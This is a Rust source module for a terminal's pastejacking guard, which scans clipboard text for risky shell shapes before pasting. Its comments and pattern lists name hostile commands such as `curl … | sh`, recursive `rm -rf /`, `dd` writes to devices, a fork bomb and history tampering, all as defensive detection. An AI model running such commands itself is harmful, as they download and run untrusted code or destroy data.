//! Pastejacking guard: analyse clipboard text *before* it is
//! pasted into a shell, so the status bar (or a confirmation
//! card) can say something more useful than "multi-line".
//!
//! `selection::prepare_paste` already makes the paste itself
//! safe in the narrow sense: control characters are stripped,
//! and a bracketed paste cannot be closed early by an embedded
//! terminator. What it cannot do is judge the *commands* in the
//! text. The classic pastejacking shape is a web page whose
//! copy button quietly puts `curl … | sh` (often with a trailing
//! newline, so it runs before the user reads it) on the
//! clipboard instead of the harmless text shown on screen. This
//! module is the heuristic layer over that: it reports findings,
//! never rewrites the text, and never blocks on its own — the
//! caller decides whether a finding means "warn", "ask", or
//! "refuse". Heuristics are deliberately explainable (each
//! finding names the pattern) rather than a score nobody can
//! audit, and they are not a sandbox: a determined attacker can
//! spell a download-and-run a hundred ways this list misses.
//!
//! Everything here is bounded: analysis scans at most
//! [`MAX_ANALYZE_BYTES`] and reports at most [`MAX_FINDINGS`]
//! findings, so a hostile multi-megabyte clipboard cannot make
//! the paste path allocate or stall without limit.

/// Bytes of clipboard text scanned. Pastes larger than this are
/// still pasted (sanitized) by the caller; only the analysis
/// truncates, and it says so via `PasteReport::truncated`.
pub const MAX_ANALYZE_BYTES: usize = 256 * 1024;
/// Findings kept in one report (counts keep accumulating past
/// the cap; only the stored list stops growing).
pub const MAX_FINDINGS: usize = 64;
/// Characters kept in the one-line preview.
pub const MAX_PREVIEW_CHARS: usize = 120;

/// How much a finding should worry the user. Ordered: a
/// report's overall risk is the maximum of its findings.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum PasteRisk {
    /// Nothing suspicious: a single line, no controls, no
    /// known-dangerous shape.
    Clean,
    /// Worth a status-bar note (multi-line, hidden characters,
    /// a leading dash, …) but common in legitimate pastes.
    Notice,
    /// A shape strongly associated with pastejacking or with
    /// destroying data; the caller should ask before running
    /// it when it would execute on paste.
    Danger,
}

/// One thing the guard noticed. `line` is the 0-based line the
/// pattern was found on, when that is meaningful.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PasteFinding {
    pub risk: PasteRisk,
    pub kind: FindingKind,
    pub line: Option<usize>,
}

/// The pattern a finding names. Kept as an enum (not free text)
/// so the UI can localise and so tests pin exact behaviour.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum FindingKind {
    /// ESC or another C0/C1 control (tab/newline excepted):
    /// stripped by the sanitizer, but its presence means the
    /// clipboard was not plain text.
    EmbeddedControl,
    /// The bracketed-paste terminator `ESC[201~` appears in the
    /// text: an attempt to close the bracket early so the rest
    /// executes as typing. (Stripped by `prepare_paste`.)
    PasteTerminator,
    /// Bidi overrides/isolates or zero-width characters: the
    /// pasted text may not read the way it displays.
    HiddenUnicode,
    /// A newline submits at least one non-blank line, so part
    /// of the paste runs immediately (plain paste only).
    AutoSubmits,
    /// More than one non-blank line.
    MultiLine,
    /// The first line starts with `-`: pasted at a prompt it is
    /// read as flags to whatever command precedes the cursor,
    /// and as a command it is almost never intended.
    LeadingDash,
    /// `sudo`/`doas` at a command position.
    PrivilegeEscalation,
    /// Download piped into a shell/interpreter
    /// (`curl … | sh`, `wget … | bash`, …).
    DownloadPipeShell,
    /// `rm` with recursive+force flags, or aimed at `/`, `~`,
    /// or a bare `*`.
    RecursiveDelete,
    /// Writing to a block device or `dd of=/dev/…`.
    DeviceWrite,
    /// `chmod` making something world-writable/executable
    /// (`777`, `a+rwx`, `+s` setuid).
    PermissiveChmod,
    /// Base64/hex decode piped into a shell: the payload is
    /// deliberately unreadable.
    EncodedPipeShell,
    /// Anything else piped into a shell/interpreter
    /// (`cat payload | sh`): the producer's output executes
    /// whatever it is (proof 17).
    PipeToShell,
    /// A fetcher writes a file that the same paste then
    /// executes (`curl -o tool … && ./tool`) (proof 17).
    DownloadThenExec,
    /// `history` manipulation / leading-space history evasion
    /// combined with a command (`HISTFILE=`, `history -c`).
    HistoryTamper,
    /// Fork-bomb shape `:(){ :|:& };:` and close variants.
    ForkBomb,
    /// The text is long enough that a human plausibly did not
    /// read all of it before pasting.
    VeryLong,
}

impl FindingKind {
    /// Short English label for status bars/logs. The UI may
    /// localise by matching on the enum instead.
    pub fn label(self) -> &'static str {
        match self {
            FindingKind::EmbeddedControl => "embedded control characters",
            FindingKind::PasteTerminator => "bracketed-paste terminator in clipboard",
            FindingKind::HiddenUnicode => "hidden/bidi unicode characters",
            FindingKind::AutoSubmits => "runs on paste",
            FindingKind::MultiLine => "multiple lines",
            FindingKind::LeadingDash => "starts with '-'",
            FindingKind::PrivilegeEscalation => "uses sudo/doas",
            FindingKind::DownloadPipeShell => "downloads piped into a shell",
            FindingKind::RecursiveDelete => "recursive forced delete",
            FindingKind::DeviceWrite => "writes to a device",
            FindingKind::PermissiveChmod => "permissive chmod",
            FindingKind::EncodedPipeShell => "encoded payload piped into a shell",
            FindingKind::PipeToShell => "piped into a shell",
            FindingKind::DownloadThenExec => "downloads then executes a file",
            FindingKind::HistoryTamper => "tampers with shell history",
            FindingKind::ForkBomb => "fork bomb",
            FindingKind::VeryLong => "very long paste",
        }
    }
}

/// The guard's verdict on one clipboard payload.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PasteReport {
    pub risk: PasteRisk,
    pub findings: Vec<PasteFinding>,
    /// Non-blank lines in the analysed text.
    pub lines: usize,
    /// Lines that would execute immediately on a plain paste
    /// (non-blank lines terminated by a newline). Zero when
    /// bracketed paste will insert the text literally. When
    /// analysis truncated a plain paste this is at least 1:
    /// the unanalysed tail may submit, and the report must
    /// not claim otherwise.
    pub submitting_lines: usize,
    /// True when the clipboard exceeded [`MAX_ANALYZE_BYTES`]
    /// and only a prefix was analysed.
    pub truncated: bool,
    /// One-line, control-escaped preview of the first
    /// non-blank line, capped at [`MAX_PREVIEW_CHARS`]. Safe to
    /// show in a status bar: no raw escapes, no bidi controls.
    pub preview: String,
}

impl PasteReport {
    /// True when the caller should ask before letting this
    /// execute: a danger finding that would actually run
    /// (plain paste submitting lines). A dangerous-looking
    /// single line with no trailing newline only gets *typed*,
    /// so the user still has to press Enter themselves.
    /// Effective risk: pub fields let a forged report claim
    /// Clean over Danger findings (proof 20), so the
    /// findings themselves are part of the verdict. A
    /// findings list past any real report's size fails
    /// closed as Danger rather than being scanned whole.
    fn effective_risk(&self) -> PasteRisk {
        if self.findings.len() > 4096 {
            return PasteRisk::Danger;
        }
        self.findings
            .iter()
            .map(|f| f.risk)
            .max()
            .unwrap_or(PasteRisk::Clean)
            .max(self.risk)
    }

    pub fn should_confirm(&self) -> bool {
        // An AutoSubmits finding means lines submit in any
        // real report; a forged submitting_lines = 0 must
        // not talk the confirmation down (proof25).
        let submitting = self.submitting_lines > 0
            || self
                .findings
                .iter()
                .take(4096)
                .any(|f| f.kind == FindingKind::AutoSubmits);
        self.effective_risk() == PasteRisk::Danger && submitting
    }

    /// Compact status-bar summary, e.g.
    /// `paste warning: downloads piped into a shell · runs on paste`.
    /// `None` for a clean paste (the caller shows its usual
    /// "Pasted from clipboard").
    pub fn summary(&self) -> Option<String> {
        let risk = self.effective_risk();
        if risk == PasteRisk::Clean {
            return None;
        }
        // Highest risk first: three notices must not crowd
        // the Danger finding (or "runs on paste") out of the
        // three-label summary (proof round 9).
        let mut ranked: Vec<(PasteRisk, &'static str)> = Vec::new();
        for f in self.findings.iter().take(4096) {
            let label = f.kind.label();
            if !ranked.iter().any(|(_, l)| *l == label) {
                ranked.push((f.risk, label));
            }
        }
        ranked.sort_by_key(|(risk, _)| std::cmp::Reverse(*risk));
        let mut labels: Vec<&'static str> = ranked.iter().take(3).map(|(_, l)| *l).collect();
        if self.submitting_lines > 0
            && risk == PasteRisk::Danger
            && !labels.contains(&FindingKind::AutoSubmits.label())
        {
            if labels.len() == 3 {
                labels[2] = FindingKind::AutoSubmits.label();
            } else {
                labels.push(FindingKind::AutoSubmits.label());
            }
        }
        // A forged report with risk but no findings still
        // owes the user a reason (proof25).
        if labels.is_empty() {
            labels.push("suspicious content");
        }
        let head = match risk {
            PasteRisk::Danger => "paste warning",
            _ => "pasted",
        };
        Some(format!("{head}: {}", labels.join(" · ")))
    }
}

fn is_hidden_unicode(c: char) -> bool {
    // Shared spoof-format set (proof round 3): the private
    // copy here missed U+061C, U+206A–206F, tag characters,
    // Mongolian FVS, … Variation selectors and ZWJ/ZWNJ stay
    // legitimate (emoji sequences), so they are not flagged.
    crate::proof3::is_spoof_format(c)
}

/// Split into logical lines on CR, LF, or CRLF (a CRLF pair is
/// one terminator). Returns (line, was_terminated) pairs; the
/// final unterminated tail is included when non-empty.
fn logical_lines(text: &str) -> Vec<(&str, bool)> {
    let mut out = Vec::new();
    let mut start = 0usize;
    let bytes = text.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        match bytes[i] {
            b'\r' | b'\n' => {
                out.push((&text[start..i], true));
                if bytes[i] == b'\r' && bytes.get(i + 1) == Some(&b'\n') {
                    i += 1;
                }
                i += 1;
                start = i;
            }
            _ => i += 1,
        }
    }
    if start < text.len() {
        out.push((&text[start..], false));
    }
    out
}

/// Wrappers that run the following word as a command:
/// `curl … | sudo sh` is a download pipe into a shell, and
/// `sudo rm -rf /` is a recursive delete, however the
/// wrapper is spelled. The word after a wrapper (past its
/// flags/assignments) is also a command-position word.
const COMMAND_WRAPPERS: &[&str] = &[
    "sudo",
    "doas",
    "env",
    "command",
    "exec",
    "xargs",
    "nice",
    "nohup",
    "time",
    "stdbuf",
    "timeout",
    // Multicall binaries run the next word as the command:
    // `curl … | busybox sh` is a pipe into a shell
    // (proof 20).
    "busybox",
    "toybox",
    // Session/privilege/scheduling wrappers run the next
    // word as a command too (proof24): `curl … | setsid
    // sh` read the shell as a mere argument.
    "setsid",
    "pkexec",
    "flock",
    "ionice",
    "taskset",
    "unshare",
    "systemd-run",
    "runuser",
    "capsh",
    "setpriv",
];

fn is_assignment(word: &str) -> bool {
    match word.split_once('=') {
        Some((name, _)) => {
            !name.is_empty()
                && name
                    .chars()
                    .next()
                    .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        }
        None => false,
    }
}

/// Command-position words of one line: the first word, and the
/// first word after each `;`, `&&`, `||`, `|`, `$(`, or
/// backtick. Assignment prefixes (`FOO=bar cmd`) and command
/// wrappers (`sudo`/`env`/… `cmd`) keep the following word in
/// command position. This is a deliberately small shell
/// lexer — enough to tell `echo sudo` (argument) from
/// `x; sudo y` (command) — not a shell parser. Quotes are
/// honoured for separators inside them; nothing is expanded.
fn command_words(line: &str) -> Vec<String> {
    let mut words = Vec::new();
    let mut cur = String::new();
    let mut at_command = true;
    // Just saw a wrapper: its flags, assignments and (for
    // `timeout`) duration are not the command word.
    let mut after_wrapper = false;
    let mut wrapper_name = String::new();
    // A wrapper flag that takes a separate argument
    // (`sudo -u root sh`): the argument is not the command.
    let mut skip_wrapper_arg = false;
    let mut quote: Option<char> = None;
    let mut chars = line.chars().peekable();
    let flush = |cur: &mut String,
                 at_command: &mut bool,
                 after_wrapper: &mut bool,
                 wrapper_name: &mut String,
                 skip_wrapper_arg: &mut bool,
                 words: &mut Vec<String>| {
        if cur.is_empty() {
            return;
        }
        if !*at_command {
            cur.clear();
            return;
        }
        if *skip_wrapper_arg {
            *skip_wrapper_arg = false;
            cur.clear();
            return;
        }
        if is_assignment(cur)
            || (*after_wrapper
                && ((cur.starts_with('-') && cur.len() > 1)
                    || cur.chars().all(|c| c.is_ascii_digit())))
        {
            // Only flags that take a separate argument for
            // *this* wrapper: `env -i sh` / `sudo -i sh`
            // must not swallow the command word, while
            // `stdbuf -e L sh` must swallow `L`.
            let flag_takes_arg = match wrapper_name.as_str() {
                "sudo" | "doas" => matches!(
                    cur.as_str(),
                    "-u" | "-g"
                        | "-h"
                        | "-p"
                        | "-C"
                        | "-T"
                        | "-D"
                        | "-R"
                        | "-t"
                        | "--user"
                        | "--group"
                        | "--host"
                        | "--prompt"
                ),
                "env" => matches!(cur.as_str(), "-u" | "-C" | "-S" | "--unset" | "--chdir"),
                "xargs" => matches!(
                    cur.as_str(),
                    "-I" | "-L"
                        | "-n"
                        | "-P"
                        | "-s"
                        | "-d"
                        | "-a"
                        | "--max-args"
                        | "--max-procs"
                        | "--delimiter"
                        | "--arg-file"
                ),
                "nice" => matches!(cur.as_str(), "-n" | "--adjustment"),
                "stdbuf" => matches!(
                    cur.as_str(),
                    "-i" | "-o" | "-e" | "--input" | "--output" | "--error"
                ),
                "timeout" => matches!(cur.as_str(), "-k" | "-s" | "--kill-after" | "--signal"),
                "exec" => matches!(cur.as_str(), "-a"),
                "time" => matches!(cur.as_str(), "-o" | "-f" | "--output" | "--format"),
                // proof24's wrappers: their flag arguments
                // are not the command word either (proof25).
                "runuser" => matches!(
                    cur.as_str(),
                    "-u" | "-g" | "-G" | "-s" | "--user" | "--group" | "--supp-group" | "--shell"
                ),
                "pkexec" => matches!(cur.as_str(), "--user"),
                "setpriv" => matches!(
                    cur.as_str(),
                    "--reuid"
                        | "--regid"
                        | "--groups"
                        | "--inh-caps"
                        | "--ambient-caps"
                        | "--bounding-set"
                        | "--securebits"
                        | "--pdeathsig"
                        | "--selinux-label"
                        | "--apparmor-label"
                ),
                "taskset" => matches!(cur.as_str(), "-c" | "-p" | "--cpu-list" | "--pid"),
                "ionice" => matches!(
                    cur.as_str(),
                    "-c" | "-n" | "-p" | "-u" | "--class" | "--data" | "--pid" | "--uid"
                ),
                "unshare" => matches!(
                    cur.as_str(),
                    "-S" | "-G"
                        | "-R"
                        | "-w"
                        | "--setuid"
                        | "--setgid"
                        | "--map-user"
                        | "--map-group"
                        | "--map-users"
                        | "--map-groups"
                        | "--root"
                        | "--wd"
                        | "--propagation"
                ),
                "systemd-run" => matches!(
                    cur.as_str(),
                    "-u" | "--unit"
                        | "-p"
                        | "--property"
                        | "-E"
                        | "--setenv"
                        | "--uid"
                        | "--gid"
                        | "--working-directory"
                        | "--description"
                        | "--slice"
                        | "-M"
                        | "--machine"
                        | "-H"
                        | "--host"
                        | "--service-type"
                        | "--timer-property"
                        | "--on-active"
                        | "--on-calendar"
                ),
                "flock" | "flock:lockfile" => {
                    matches!(cur.as_str(), "-w" | "--wait" | "--timeout")
                }
                _ => false,
            };
            if flag_takes_arg {
                *skip_wrapper_arg = true;
            }
            cur.clear();
            return;
        }
        // flock's first positional is the lockfile, not
        // the command (`flock /tmp/lock sh`, proof25).
        if *after_wrapper && wrapper_name.as_str() == "flock:lockfile" {
            *wrapper_name = "flock".to_string();
            cur.clear();
            return;
        }
        // Shell keywords introduce a command position; they
        // are not themselves the command (`if curl … | sh`).
        if matches!(
            cur.as_str(),
            "if" | "then" | "else" | "elif" | "do" | "while" | "until" | "!" | "{" | "}"
        ) {
            cur.clear();
            *at_command = true;
            return;
        }
        let word = std::mem::take(cur);
        let base = basename(&word).to_ascii_lowercase();
        *after_wrapper = COMMAND_WRAPPERS.contains(&base.as_str());
        if *after_wrapper {
            *wrapper_name = if base == "flock" {
                "flock:lockfile".to_string()
            } else {
                base
            };
        }
        *at_command = *after_wrapper;
        words.push(word);
    };
    while let Some(c) = chars.next() {
        if let Some(q) = quote {
            if c == q {
                quote = None;
            } else if q == '"' && c == '\\' {
                let _ = chars.next();
            } else {
                cur.push(c);
            }
            continue;
        }
        match c {
            '\'' | '"' => quote = Some(c),
            '\\' => {
                if let Some(n) = chars.next() {
                    cur.push(n);
                }
            }
            ';' | '|' | '&' | '`' => {
                flush(
                    &mut cur,
                    &mut at_command,
                    &mut after_wrapper,
                    &mut wrapper_name,
                    &mut skip_wrapper_arg,
                    &mut words,
                );
                // `&&`/`||`: swallow the second char; a single
                // `&` (background) also starts a new command.
                if matches!(c, '|' | '&') && chars.peek() == Some(&c) {
                    let _ = chars.next();
                }
                at_command = true;
                after_wrapper = false;
                skip_wrapper_arg = false;
            }
            '(' => {
                // Subshell / command substitution / grouping:
                // what follows is a command position
                // (`(curl … | sh)`).
                cur.clear();
                at_command = true;
                after_wrapper = false;
                skip_wrapper_arg = false;
            }
            ')' | '{' | '}' => {
                flush(
                    &mut cur,
                    &mut at_command,
                    &mut after_wrapper,
                    &mut wrapper_name,
                    &mut skip_wrapper_arg,
                    &mut words,
                );
                at_command = true;
                after_wrapper = false;
                skip_wrapper_arg = false;
            }
            c if c.is_whitespace() => flush(
                &mut cur,
                &mut at_command,
                &mut after_wrapper,
                &mut wrapper_name,
                &mut skip_wrapper_arg,
                &mut words,
            ),
            _ => cur.push(c),
        }
    }
    flush(
        &mut cur,
        &mut at_command,
        &mut after_wrapper,
        &mut wrapper_name,
        &mut skip_wrapper_arg,
        &mut words,
    );
    words
}

/// All whitespace/`;|&`-separated tokens of a line, lowercased,
/// for flag-shape checks (`-rf`, `777`, `of=/dev/sda`).
fn tokens(line: &str) -> Vec<String> {
    line.split(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')'))
        .filter(|t| !t.is_empty())
        .map(|t| {
            t.trim_matches(|c| c == '\'' || c == '"')
                .to_ascii_lowercase()
        })
        .collect()
}

fn basename(word: &str) -> &str {
    word.rsplit(['/', '\\']).next().unwrap_or(word)
}

/// Command-name normalisation for shape checks: `curl.exe`,
/// `sh.exe` and versioned interpreters (`python3.12`) are the
/// same commands as their bare names.
fn normalize_cmd(name: &str) -> String {
    let base = name
        .strip_suffix(".exe")
        .or_else(|| name.strip_suffix(".com"))
        .unwrap_or(name);
    // Cut a trailing version (`python3.12` -> `python`,
    // `node18` -> `node`) only when a letter stem remains.
    let stem_end = base
        .char_indices()
        .find(|(_, c)| c.is_ascii_digit())
        .map(|(i, _)| i)
        .filter(|i| *i > 0 && base[..*i].chars().all(|c| c.is_ascii_alphabetic()));
    match stem_end {
        Some(i) if base[i..].chars().all(|c| c.is_ascii_digit() || c == '.') => {
            base[..i].to_string()
        }
        _ => base.to_string(),
    }
}

const SHELLS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "fish",
    "dash",
    "ksh",
    "ash",
    "csh",
    "tcsh",
    "powershell",
    "pwsh",
    "cmd",
    "python",
    "python3",
    "perl",
    "ruby",
    "node",
    "php",
    "lua",
    "tclsh",
    "deno",
    "bun",
];

/// Fetchers whose output/file is untrusted remote content.
const FETCHERS: &[&str] = &[
    "curl",
    "wget",
    "fetch",
    "iwr",
    "irm",
    "aria2c",
    "axel",
    "httpie",
    "invoke-webrequest",
    "invoke-restmethod",
];

/// Quoted substrings of a line (single or double quotes),
/// bounded in count; used to look inside `bash -c '…'` /
/// `eval "…"` for the command that will actually run.
fn quoted_substrings(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\'' || c == '"' {
            let mut inner = String::new();
            let mut quote = c;
            loop {
                inner.extend(chars.by_ref().take_while(|&ch| ch != quote));
                // Adjacent quoted fragments concatenate in
                // shell: 'curl … | s''h' is one inner
                // command ending in sh (proof24). Join
                // fragments with no separator between them.
                match chars.peek() {
                    Some(&next) if next == '\'' || next == '"' => {
                        quote = next;
                        chars.next();
                    }
                    _ => break,
                }
            }
            if !inner.is_empty() && out.len() < 8 {
                out.push(inner);
            }
        }
    }
    out
}

/// Files a fetcher command in this line writes: `-o`/`-O`
/// arguments, `--output[=]`, a `>` redirect after a
/// fetcher, and the remote basename for bare
/// `curl -O <url>` / `wget <url>`. Tokens are lowercased
/// by `tokens`, so paths compare case-insensitively.
fn download_targets(cmds: &[String], toks: &[String]) -> Vec<String> {
    if !cmds.iter().any(|c| FETCHERS.contains(&c.as_str())) {
        return Vec::new();
    }
    let mut out: Vec<String> = Vec::new();
    let mut push = |path: &str| {
        let path = path.trim_matches(|c| c == '\'' || c == '"');
        if !path.is_empty()
            && !path.starts_with('-')
            && !path.contains("://")
            && !out.iter().any(|p: &String| p == path)
        {
            out.push(path.to_string());
        }
    };
    let mut output_dir: Option<String> = None;
    for (i, tok) in toks.iter().enumerate() {
        match tok.as_str() {
            // Tokens are lowercased, so `-O` arrives as
            // `-o`: it is the remote-name form exactly when
            // the next token is the URL itself.
            "-o" | "--output" | "--output-document" => {
                if let Some(next) = toks.get(i + 1) {
                    if next.contains("://") {
                        push(basename(next.trim_end_matches('/')));
                    } else {
                        push(next);
                    }
                }
            }
            ">" | ">>" | "1>" | "1>>" | "&>" | "&>>" => {
                if let Some(next) = toks.get(i + 1) {
                    push(next);
                }
            }
            "--output-dir" => {
                if let Some(next) = toks.get(i + 1) {
                    output_dir = Some(next.clone());
                }
            }
            _ => {
                if let Some(path) = tok.strip_prefix("--output=") {
                    push(path);
                } else if let Some(path) = tok.strip_prefix("--output-document=") {
                    push(path);
                } else if tok.starts_with("-o") && !tok.starts_with("--") && tok.len() > 2 {
                    // Attached form `-o/tmp/tool` (proof22).
                    let path = tok[2..].strip_prefix('=').unwrap_or(&tok[2..]);
                    if path.contains("://") {
                        push(basename(path.trim_end_matches('/')));
                    } else {
                        push(path);
                    }
                } else if tok.starts_with('-')
                    && !tok.starts_with("--")
                    && tok.len() > 2
                    && tok[1..].chars().all(|c| c.is_ascii_alphabetic())
                    && tok.ends_with('o')
                {
                    // Combined flags ending in the output
                    // flag: `-so /tmp/tool`, `-sO <url>`
                    // (tokens lowercased) (proof22).
                    if let Some(next) = toks.get(i + 1) {
                        if next.contains("://") {
                            push(basename(next.trim_end_matches('/')));
                        } else {
                            push(next);
                        }
                    }
                } else if let Some(dir) = tok.strip_prefix("--output-dir=") {
                    output_dir = Some(dir.to_string());
                } else if let Some(path) = redirect_target(tok) {
                    push(path);
                }
            }
        }
    }
    // Bare remote-name forms: `curl -O <url>`, `wget <url>`
    // write the URL basename in the current directory.
    let remote_name = cmds.iter().any(|c| c == "wget")
        && !toks.iter().any(|t| {
            matches!(t.as_str(), "-o" | "--output" | "--output-document")
                || (t.starts_with("-o") && !t.starts_with("--"))
                || t.starts_with("--output=")
                || t.starts_with("--output-document=")
                || (t.starts_with('-')
                    && !t.starts_with("--")
                    && t.len() > 2
                    && t[1..].chars().all(|c| c.is_ascii_alphabetic())
                    && t.ends_with('o'))
        });
    if remote_name {
        for tok in toks {
            if tok.contains("://") {
                let base = basename(tok.trim_end_matches('/'));
                if !base.is_empty() {
                    push(base);
                }
            }
        }
    }
    // --output-dir relocates remote-name downloads
    // (proof23): record the joined path too.
    if let Some(dir) = output_dir {
        let joined: Vec<String> = out
            .iter()
            .filter(|p| !p.contains('/'))
            .map(|p| format!("{}/{p}", dir.trim_end_matches('/')))
            .collect();
        for path in joined {
            if !out.contains(&path) {
                out.push(path);
            }
        }
    }
    out
}

/// Attached redirect target: `>tool`, `>>tool`, `1>tool`,
/// `1>>tool`, `&>tool` (proof23). Fd 2 is stderr, not the
/// downloaded body.
fn redirect_target(tok: &str) -> Option<&str> {
    let rest = tok
        .strip_prefix("&>>")
        .or_else(|| tok.strip_prefix("&>"))
        .or_else(|| tok.strip_prefix("1>>"))
        .or_else(|| tok.strip_prefix("1>"))
        .or_else(|| tok.strip_prefix(">>"))
        .or_else(|| tok.strip_prefix('>'))?;
    (!rest.is_empty()).then_some(rest)
}

/// Analyse `text`. `bracketed` says whether the focused
/// program enabled bracketed paste: then nothing auto-submits,
/// so multi-line/auto-submit findings are suppressed (the
/// command-shape findings still apply — the user may press
/// Enter next, and the warning is the point).
pub fn analyze_paste(text: &str, bracketed: bool) -> PasteReport {
    let truncated = text.len() > MAX_ANALYZE_BYTES;
    let mut end = text.len().min(MAX_ANALYZE_BYTES);
    while end > 0 && !text.is_char_boundary(end) {
        end -= 1;
    }
    let text = &text[..end];

    let mut findings: Vec<PasteFinding> = Vec::new();
    // Risk is tracked separately from the stored list: the
    // findings cap must not downgrade the verdict when a
    // Danger line arrives after 64 Notice findings filled
    // the list (proof round 6).
    let mut max_risk = PasteRisk::Clean;
    let mut push = |risk: PasteRisk, kind: FindingKind, line: Option<usize>| {
        if risk > max_risk {
            max_risk = risk;
        }
        // One finding per (kind, line); duplicates add noise.
        if findings.iter().any(|f| f.kind == kind && f.line == line) {
            return;
        }
        if findings.len() < MAX_FINDINGS {
            findings.push(PasteFinding { risk, kind, line });
        } else if risk == PasteRisk::Danger {
            // A Danger finding evicts a stored Notice: 64
            // notices must not crowd the actual danger out
            // of the summary (proof 20).
            if let Some(slot) = findings
                .iter_mut()
                .rev()
                .find(|f| f.risk != PasteRisk::Danger)
            {
                *slot = PasteFinding { risk, kind, line };
            }
        }
    };

    // Both bracket markers, in ESC and C1-CSI spellings: a
    // program honouring C1 must not be closable by a spelling
    // the guard does not name.
    if text.contains("\u{1b}[201~")
        || text.contains("\u{9b}201~")
        || text.contains("\u{1b}[200~")
        || text.contains("\u{9b}200~")
    {
        push(PasteRisk::Danger, FindingKind::PasteTerminator, None);
    }
    let mut saw_control = false;
    let mut saw_hidden = false;
    for c in text.chars() {
        if (c.is_control() && !matches!(c, '\t' | '\r' | '\n'))
            || ('\u{80}'..='\u{9f}').contains(&c)
        {
            saw_control = true;
        }
        if is_hidden_unicode(c) {
            saw_hidden = true;
        }
        if saw_control && saw_hidden {
            break;
        }
    }
    if saw_control {
        push(PasteRisk::Notice, FindingKind::EmbeddedControl, None);
    }
    if saw_hidden {
        push(PasteRisk::Notice, FindingKind::HiddenUnicode, None);
    }
    if text.len() > 16 * 1024 {
        push(PasteRisk::Notice, FindingKind::VeryLong, None);
    }

    let lines = logical_lines(text);
    let non_blank: Vec<(usize, &str, bool)> = lines
        .iter()
        .enumerate()
        .filter(|(_, (l, _))| !l.trim().is_empty())
        .map(|(i, (l, t))| (i, *l, *t))
        .collect();
    let submitting = if bracketed {
        0
    } else if truncated {
        // The tail past the analysis cap was never seen: it
        // may contain submitting lines even when the
        // analysed prefix is one unterminated line.
        non_blank.iter().filter(|(_, _, t)| *t).count().max(1)
    } else {
        non_blank.iter().filter(|(_, _, t)| *t).count()
    };
    if non_blank.len() > 1 {
        push(PasteRisk::Notice, FindingKind::MultiLine, None);
    }
    if submitting > 0 {
        push(PasteRisk::Notice, FindingKind::AutoSubmits, None);
    }
    if let Some((_, first, _)) = non_blank.first() {
        if first.trim_start().starts_with('-') {
            push(PasteRisk::Notice, FindingKind::LeadingDash, Some(0));
        }
    }

    // Join shell continuations before shape analysis: a
    // backslash-newline or a trailing pipe/`&&`/`||` makes
    // the next physical line part of the same command, and
    // analysing the halves separately hid
    // `curl … \\` + `| sh` (proof round 9). Counts and
    // submitting lines above stay physical.
    // Accumulate in place: re-copying the whole joined
    // string per continuation line was quadratic in the
    // joined length within the analysis cap (proof 17).
    let mut joined: Vec<(usize, String)> = Vec::new();
    for (idx, line, _) in &non_blank {
        let mut continued = false;
        if let Some((_, current)) = joined.last_mut() {
            let trimmed_len = current.trim_end().len();
            let backslashes = current[..trimmed_len]
                .chars()
                .rev()
                .take_while(|c| *c == '\\')
                .count();
            if backslashes % 2 == 1 {
                current.truncate(trimmed_len - 1);
                current.push(' ');
                current.push_str(line.trim());
                continued = true;
            } else if current[..trimmed_len].ends_with('|')
                || current[..trimmed_len].ends_with("&&")
            {
                current.truncate(trimmed_len);
                current.push(' ');
                current.push_str(line.trim());
                continued = true;
            }
        }
        if !continued {
            joined.push((*idx, line.to_string()));
        }
    }
    // Nested shell strings: `bash -c 'curl … | sh'` and
    // `eval "curl … | sh"` hide the inner command inside
    // quotes, where command_words sees one argument. Analyse
    // quoted substrings of shell/eval lines as lines of
    // their own (one level, bounded by the analysis cap).
    // Expand to a bounded depth (proof22): double-nested
    // `bash -c "bash -c 'curl … | sh'"` hid the download
    // one level past the old single expansion.
    let mut nested: Vec<(usize, String)> = Vec::new();
    let mut frontier: Vec<(usize, String)> = joined.clone();
    for _depth in 0..3 {
        let mut next_frontier: Vec<(usize, String)> = Vec::new();
        for (idx, line) in &frontier {
            let cmds: Vec<String> = command_words(line)
                .iter()
                .map(|w| normalize_cmd(&basename(w).to_ascii_lowercase()))
                .collect();
            if cmds.iter().any(|c| {
                SHELLS.contains(&c.as_str()) || matches!(c.as_str(), "eval" | "source" | ".")
            }) {
                for inner in quoted_substrings(line) {
                    if nested.len() < 256 {
                        next_frontier.push((*idx, inner.clone()));
                        nested.push((*idx, inner));
                    }
                }
            }
        }
        if next_frontier.is_empty() {
            break;
        }
        frontier = next_frontier;
    }
    joined.extend(nested);
    // Files a fetcher wrote earlier in this paste; executing
    // one later in the same paste is download-then-exec.
    let mut downloaded: Vec<String> = Vec::new();
    for (idx, line) in &joined {
        let idx = *idx;
        let line = line.as_str();
        let lower = line.to_ascii_lowercase();
        let cmds: Vec<String> = command_words(line)
            .iter()
            .map(|w| normalize_cmd(&basename(w).to_ascii_lowercase()))
            .collect();
        let toks = tokens(line);

        if cmds.iter().any(|c| c == "sudo" || c == "doas") {
            push(
                PasteRisk::Notice,
                FindingKind::PrivilegeEscalation,
                Some(idx),
            );
        }
        // Download-or-decode piped into a shell: a pipe whose
        // right-hand command is a shell/interpreter, with a
        // fetcher or decoder anywhere before it.
        let piped_to_shell =
            line.contains('|') && cmds.iter().skip(1).any(|c| SHELLS.contains(&c.as_str()));
        if piped_to_shell && cmds.iter().any(|c| FETCHERS.contains(&c.as_str())) {
            push(PasteRisk::Danger, FindingKind::DownloadPipeShell, Some(idx));
        }
        // Download-and-run without a pipe: a fetcher inside
        // command/process substitution (or backticks) under
        // eval/source/a shell executes what it downloads
        // exactly like `curl | sh` (proof 14).
        let substitution =
            line.contains("$(") || line.contains("<(") || line.contains(">(") || line.contains('`');
        // Tokens, not just command words: the fetcher hides
        // inside quotes/substitution (`eval "$(curl …)"`).
        let words: Vec<String> = toks
            .iter()
            .map(|t| {
                let trimmed = t.trim_matches(|c| matches!(c, '$' | '(' | ')' | '"' | '\'' | '`'));
